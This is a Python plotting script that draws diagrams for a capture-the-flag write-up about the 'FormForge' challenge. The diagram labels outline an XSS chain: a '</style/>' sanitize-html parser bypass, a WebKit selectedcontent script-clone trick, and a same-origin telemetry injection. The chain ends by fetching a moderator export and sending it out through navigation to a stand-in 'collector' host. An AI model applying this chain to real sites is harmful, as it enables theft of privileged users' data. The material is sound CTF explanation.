#!/usr/bin/env python3
"""Generate the analysis diagrams for the FormForge writeup."""
import os
import matplotlib
matplotlib.use("Agg")
import matplotlib.pyplot as plt
from matplotlib.patches import FancyBboxPatch, FancyArrowPatch

OUT = "C:/Users/ASUS/Downloads/BackdoorCTF_2026/writeups/formforge/assets"
os.makedirs(OUT, exist_ok=True)
plt.rcParams.update({"font.size": 10, "axes.titlesize": 12})


def panel(ax, x, y, w, h, title, fc="#f7f9fc", ec="#46627f"):
    ax.add_patch(FancyBboxPatch((x, y), w, h, boxstyle="round,pad=0.03,rounding_size=0.12",
                                fc=fc, ec=ec, lw=1.6))
    ax.text(x + 0.16, y + h - 0.28, title, ha="left", va="center",
            fontsize=11.5, fontweight="bold", color=ec)


def code_box(ax, x, y, w, h, text, fc="#11151c", ec="#3c4655", size=9.2):
    ax.add_patch(FancyBboxPatch((x, y), w, h, boxstyle="round,pad=0.02,rounding_size=0.08",
                                fc=fc, ec=ec, lw=1.0))
    ax.text(x + 0.12, y + h / 2, text, ha="left", va="center",
            fontsize=size, family="monospace", color="#e8edf3")


def info_box(ax, x, y, w, h, title, lines, fc, ec, title_size=10.5, body_size=8.7):
    ax.add_patch(FancyBboxPatch((x, y), w, h, boxstyle="round,pad=0.03,rounding_size=0.10",
                                fc=fc, ec=ec, lw=1.5))
    ax.text(x + w / 2, y + h - 0.21, title, ha="center", va="center",
            fontsize=title_size, fontweight="bold", color=ec)
    for i, line in enumerate(lines):
        ax.text(x + 0.12, y + h - 0.49 - i * 0.235, line, ha="left", va="center",
                fontsize=body_size, color="#222222")


# ---------------- 03: the </style/> parser split ----------------
fig, ax = plt.subplots(figsize=(13.7, 5.9), constrained_layout=True)
ax.set_xlim(0, 13.7)
ax.set_ylim(0, 5.9)
ax.axis("off")

panel(ax, 0.25, 0.42, 6.25, 5.0, "1. sanitize-html 2.17.5 (htmlparser2)", fc="#eef4fb", ec="#2c5c9a")
panel(ax, 7.20, 0.42, 6.25, 5.0, "2. browser HTML5 parser (WebKit)", fc="#f2f8ee", ec="#2e6b34")

code_box(ax, 0.48, 3.78, 5.78, 0.82,
         '<style>x</style/><select>...payload...</select></style>', size=9.0)

left_lines = [
    '- <style> is in htmlparser2 raw-text (nonTextTags) mode.',
    '- It closes only on "</style" + ">" or whitespace.',
    '- "</style/>" does not match, so everything after it',
    '  stays inside <style> and no attributes are parsed.',
    '- style is allowed and allowVulnerableTags is true.',
    '- ontext path: result += text (no escaping)',
]
for i, line in enumerate(left_lines):
    ax.text(0.50, 3.48 - i * 0.31, line, ha="left", va="center", fontsize=9.1, color="#1f2933")

ax.add_patch(FancyBboxPatch((0.48, 0.68), 5.78, 0.78, boxstyle="round,pad=0.02,rounding_size=0.08",
                            fc="#e5f4e8", ec="#2e7d32", lw=1.3))
ax.text(0.63, 1.18, "output: the exact same payload, byte-for-byte", ha="left", va="center",
        fontsize=9.5, fontweight="bold", color="#1e5c22")
ax.text(0.63, 0.90, "tags and attributes the allowlist would reject are now in the page", ha="left",
        va="center", fontsize=8.8, color="#2f4f33")

ax.annotate("", xy=(7.05, 2.90), xytext=(6.62, 2.90),
            arrowprops=dict(arrowstyle="-|>", color="#444444", lw=2.0))
ax.text(6.84, 3.20, "same\nstring", ha="center", va="bottom", fontsize=8.5, color="#444444")

code_box(ax, 7.43, 3.78, 5.78, 0.82,
         '<style>x</style/><select>...payload...</select></style>', size=9.0)

right_lines = [
    '- "</style/>" is an end tag with a solidus. It closes <style>',
    '  immediately after the single x.',
    '- The payload bytes are now parsed as ordinary live markup,',
    '  with arbitrary tags and attributes.',
    '- The final "</style>" is an unmatched end tag and is ignored.',
]
for i, line in enumerate(right_lines):
    ax.text(7.45, 3.48 - i * 0.31, line, ha="left", va="center", fontsize=9.1, color="#1f2933")

code_box(ax, 7.43, 1.20, 5.78, 0.78,
         '<select><button><selectedcontent>...</selectedcontent></button>\n'
         '        <option><svg><g><script href="..."></script></g></svg></option></select>',
         fc="#16211a", ec="#3d6b43", size=8.1)

fig.suptitle("Same bytes, two parsers: </style/> closes in WebKit but not in htmlparser2", fontsize=13)
fig.savefig(f"{OUT}/03-mxss.png", dpi=160)
plt.close(fig)


# ---------------- 05: selectedcontent clone path ----------------
fig, ax = plt.subplots(figsize=(13.7, 6.4), constrained_layout=True)
ax.set_xlim(0, 13.7)
ax.set_ylim(0, 6.4)
ax.axis("off")

panel(ax, 0.20, 0.35, 4.10, 5.55, "1. template parse + strip", fc="#eef4fb", ec="#2c5c9a")
panel(ax, 4.80, 0.35, 4.10, 5.55, "2. second parse connects it", fc="#f5f1fb", ec="#5b3d8a")
panel(ax, 9.40, 0.35, 4.10, 5.55, "3. cloned SVG script executes", fc="#f0f8ed", ec="#2e6b34")

code_box(ax, 0.43, 3.92, 3.64, 1.42,
         '<select>\n  <button>\n    <selectedcontent></selectedcontent>\n  <option>\n    <svg>\n      <g><script href="..."></script></g>',
         size=7.7)
ax.text(0.45, 3.58, "strip step:", fontsize=9.2, fontweight="bold", color="#2c5c9a")
ax.text(0.45, 3.28, "querySelectorAll('svg > script')", fontsize=8.5, family="monospace", color="#222222")
ax.text(0.45, 2.95, "Only direct children are removed.", fontsize=8.8, color="#222222")
ax.text(0.45, 2.62, "The script sits under <g>, so it survives.", fontsize=8.8, color="#222222")
ax.text(0.45, 2.14, "At this point the nested script is parser-created:", fontsize=8.8, color="#222222")
ax.text(0.45, 1.82, "parserInserted = true -> inert.", fontsize=8.8, color="#222222")
ax.text(0.45, 1.28, "selector used by preview.js", fontsize=8.0, color="#6b7280", style="italic")
ax.text(0.45, 0.84, "The strip runs before selectedcontent connects.", fontsize=7.9, color="#6b7280", style="italic")

ax.annotate("", xy=(4.74, 3.05), xytext=(4.36, 3.05),
            arrowprops=dict(arrowstyle="-|>", color="#444444", lw=1.9))

ax.text(5.02, 5.16, "connection post-steps:", fontsize=9.2, fontweight="bold", color="#5b3d8a")
seq = [
    "HTMLSelectedContentElement::postConnectionSteps()",
    "  -> HTMLSelectElement::updateSelectedContent(...)",
    "    -> HTMLSelectedContentElement::updateFromOption(...)",
    "      -> HTMLOptionElement::cloneIntoSelectedContent()",
]
for i, line in enumerate(seq):
    ax.text(5.02, 4.86 - i * 0.23, line, fontsize=6.0, family="monospace", color="#222222")

code_box(ax, 5.00, 3.14, 3.70, 0.86,
         "for (RefPtr child = firstChild();\n"
         "     child; child = child->nextSibling())\n"
         "    newChildren.append(child->cloneNode(CloneSubtree::Yes));",
         size=6.2)

ax.text(5.02, 2.80, "WebKit r2388 has no script/frame filter here.", fontsize=8.5, fontweight="bold", color="#5b3d8a")
ax.text(5.02, 2.46, "cloneNode(CloneSubtree::Yes) copies the whole subtree.", fontsize=8.2, color="#222222")
ax.text(5.02, 2.12, "Our direct child is <svg>; its <g><script> is cloned too.", fontsize=8.2, color="#1e5c22", fontweight="bold")
ax.text(5.02, 1.72, "The <g> wrapper only exists to defeat preview.js's strip.", fontsize=8.1, color="#222222")
ax.text(5.02, 1.36, "This runs synchronously while el.innerHTML is parsed.", fontsize=8.2, color="#222222")
ax.text(5.02, 0.94, "Playwright 1.65.1 pins this WebKit build.", fontsize=7.8, color="#6b7280", style="italic")
ax.text(5.02, 0.62, "WebKit added a script/frame filter a few days later.", fontsize=7.8, color="#6b7280", style="italic")

ax.annotate("", xy=(9.34, 3.05), xytext=(8.96, 3.05),
            arrowprops=dict(arrowstyle="-|>", color="#444444", lw=1.9))

ax.text(9.64, 5.16, "original <svg><script> in <option>:", fontsize=8.6, fontweight="bold", color="#222222")
ax.text(9.64, 4.82, "parserInserted = true  -> inert", fontsize=8.2, family="monospace", color="#555555")
ax.text(9.64, 4.32, "clone in <selectedcontent>:", fontsize=8.8, fontweight="bold", color="#2e6b34")
code_box(ax, 9.62, 3.42, 3.66, 0.76,
         "SVGScriptElement::create(\n"
         "    tagQName(), document, false, alreadyStarted())",
         size=7.0)
ax.text(9.64, 3.10, "parserInserted = false", fontsize=8.2, family="monospace", color="#1e5c22")
ax.text(9.64, 2.78, "alreadyStarted = false", fontsize=8.2, family="monospace", color="#1e5c22")
ax.text(9.64, 2.38, "ScriptElement::postConnectionSteps()", fontsize=7.8, family="monospace", color="#222222")
ax.text(9.64, 2.08, "  -> prepareScript() -> load href", fontsize=7.8, family="monospace", color="#222222")
ax.text(9.64, 1.62, "script-src 'self' permits the same-origin gadget", fontsize=8.3, color="#1e5c22", fontweight="bold")
ax.text(9.64, 1.28, "(CSP blocks inline script, not this external load)", fontsize=8.0, color="#4b5563")
ax.text(9.64, 0.86, "The option's original script stays inert; only the clone runs.", fontsize=7.9, color="#222222")

fig.suptitle("WebKit r2388 <selectedcontent> clones every option child and revives the nested SVG script", fontsize=12.5)
fig.savefig(f"{OUT}/05-clone-path.png", dpi=160)
plt.close(fig)


# ---------------- 06: full exploit flow ----------------
fig, ax = plt.subplots(figsize=(13.7, 7.8), constrained_layout=True)
ax.set_xlim(0, 13.7)
ax.set_ylim(0.85, 7.65)
ax.axis("off")

xs_left, xs_right = 0.25, 6.95
bw = 6.45
bh = 1.38
ys = [6.05, 4.40, 2.75, 1.10]

info_box(ax, xs_left, ys[0], bw, bh, "1. Attacker",
         ["POST /api/forms  markup=<style>x</style/>...",
          "POST /forms/<id>/report pushes the id into the bot queue"],
         "#eef4fb", "#2c5c9a")
info_box(ax, xs_left, ys[1], bw, bh, "2. Sanitizer bypass (sanitize-html 2.17.5)",
         ["allowedTags includes style; allowVulnerableTags: true",
          "htmlparser2 does not close <style> on </style/>",
          "browser gets arbitrary tags and attributes byte-for-byte"],
         "#f0f6fc", "#2c5c9a")
info_box(ax, xs_left, ys[2], bw, bh, "3. preview.js: template parse + strip",
         ["tpl.innerHTML = JSON.parse(#form-data)",
          "strip removes only direct svg > script children",
          "our <svg><g><script> survives the strip"],
         "#eef4fb", "#2c5c9a")
info_box(ax, xs_left, ys[3], bw, bh, "4. preview.js: second parse + WebKit clone",
         ["el.innerHTML = tpl.innerHTML; selectedcontent connects",
          "cloneIntoSelectedContent clones option children",
          "nested SVG script clone gets parserInserted=false and runs"],
         "#f2f8ee", "#2e6b34")

info_box(ax, xs_right, ys[3], bw, bh, "5. Same-origin telemetry gadget",
         ["href=/static/js/telemetry.js?page=... (script-src 'self')",
          "server replaces only \" with \\\" in the page query",
          "raw query starts \\\"; -> server emits \\\\\"; and closes JS string"],
         "#f2f8ee", "#2e6b34")
info_box(ax, xs_right, ys[2], bw, bh, "6. Read the moderator export",
         ["fetch('/moderator/export') with the bot's ff_mod cookie",
          "connect-src 'self' permits the same-origin request",
          "response body is the flag"],
         "#f2f8ee", "#2e6b34")
info_box(ax, xs_right, ys[1], bw, bh, "7. Exfiltrate by navigation",
         ["location='https://collector/?f='+encodeURIComponent(flag)",
          "CSP has no navigate-to directive; top-level navigation is allowed",
          "connect-src does not block leaving the page"],
         "#fff6e8", "#9a5b13")
info_box(ax, xs_right, ys[0], bw, bh, "8. Collector",
         ["receives GET /?f=flag%7B...%7D from the moderator IP",
          "live hit arrived from 136.71.2.216 (Safari 27.2 UA)",
          "flag recovered inside the 1.5 s review wait"],
         "#fdeeee", "#8f1f1f")

# arrows: down the left column, across at the bottom, up the right column
for i in range(3):
    y0 = ys[i] - 0.03
    y1 = ys[i + 1] + bh + 0.03
    ax.annotate("", xy=(xs_left + bw / 2, y1), xytext=(xs_left + bw / 2, y0),
                arrowprops=dict(arrowstyle="-|>", color="#444444", lw=1.8))
    ax.annotate("", xy=(xs_right + bw / 2, y0), xytext=(xs_right + bw / 2, y1),
                arrowprops=dict(arrowstyle="-|>", color="#444444", lw=1.8))
ax.annotate("", xy=(xs_right - 0.03, ys[3] + bh / 2), xytext=(xs_left + bw + 0.03, ys[3] + bh / 2),
            arrowprops=dict(arrowstyle="-|>", color="#444444", lw=1.8))

fig.suptitle("FormForge: raw-style mXSS -> WebKit selectedcontent clone -> same-origin fetch -> navigation", fontsize=13.5)
fig.savefig(f"{OUT}/06-exploit-flow.png", dpi=160)
plt.close(fig)

print("figures written to", OUT)
